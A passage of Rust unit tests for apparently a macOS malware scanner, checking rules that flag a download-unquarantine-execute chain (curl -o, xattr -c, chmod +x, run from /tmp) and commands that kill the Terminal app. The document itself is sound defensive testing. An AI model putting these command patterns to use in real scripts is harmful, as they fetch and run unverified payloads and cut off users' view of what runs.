            "#!/bin/sh\n# {}\n{CHAIN}/tmp/x\n",
            "日本語のコメント".repeat(20)
        );
        assert!(eval("x.sh", body.as_bytes()).is_some());
        let mut cut = b"#!/bin/sh\n# a".to_vec();
        while cut.len() < 511 {
            cut.extend_from_slice("é".as_bytes());
        }
        assert_eq!(cut.len(), 511);
        cut.extend_from_slice("é\n".as_bytes());
        cut.extend_from_slice(format!("{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("y.sh", &cut).is_some());
        let mut stray = format!("#!/bin/sh\n# {}", "日本語".repeat(40)).into_bytes();
        stray.push(0xE9);
        stray.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("z.sh", &stray).is_some());
    }

    /// Valid UTF-8 that is mostly control characters is still not text.
    #[test]
    fn control_prefix_ignored() {
        let mut body = "\u{1}\u{85}".repeat(150).into_bytes();
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A match in documentation is not run by anything.
    #[test]
    fn docs_ignored() {
        let body = format!("{CHAIN}/tmp/x\n");
        assert!(eval("README.md", body.as_bytes()).is_none());
    }

    /// File-controlled target text is escaped in the description.
    #[test]
    fn target_escaped() {
        let t = "'/tmp/a,b;c'";
        let body = format!("curl -o {t} U && xattr -c {t} && chmod +x {t} && {t}\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert!(sig.description.contains("/tmp/a%2Cb%3Bc"));
    }
}

mod terminal_kill {
    use crate::engine::evaluate::Rule;
    use crate::rules::text::terminal_kill::TerminalKillRule;
    use crate::ScanContext;

    fn hit(text: &str) -> bool {
        let ctx = ScanContext::from_embedded_bytes("x.sh", text.as_bytes().to_vec(), false);
        TerminalKillRule
            .evaluate(&ctx)
            .expect("applicable")
            .is_some()
    }

    /// Plain, optioned, quoted, absolute-path and AppleScript forms fire.
    #[test]
    fn forms_fire() {
        assert!(hit("killall Terminal"));
        assert!(hit("killall Terminal\n"));
        assert!(hit("pkill -9 Terminal"));
        assert!(hit("pkill -9  -KILL\tTerminal;"));
        assert!(hit("/usr/bin/killall 'Terminal'"));
        assert!(hit("do shell script \"killall Terminal\""));
        assert!(hit("x\0killall Terminal\0y"));
    }

    /// Longer names, other words and bare text do not fire.
    #[test]
    fn near_misses() {
        assert!(!hit("killall TerminalHelper"));
        assert!(!hit("killall Terminal.app"));
        assert!(!hit("killall Terminal_x"));
        assert!(!hit("mykillall Terminal"));
        assert!(!hit("my-pkill Terminal"));
        assert!(!hit("killall terminal"));
        assert!(!hit("killall Finder"));
        assert!(!hit("pkill -a -b -c Terminal"));
        assert!(!hit("pkill -123456789 Terminal"));
        assert!(!hit("killall    \n Terminal"));
        assert!(!hit("killallTerminal"));
        assert!(!hit("open -a Terminal"));
        assert!(!hit("Terminal"));
    }
}
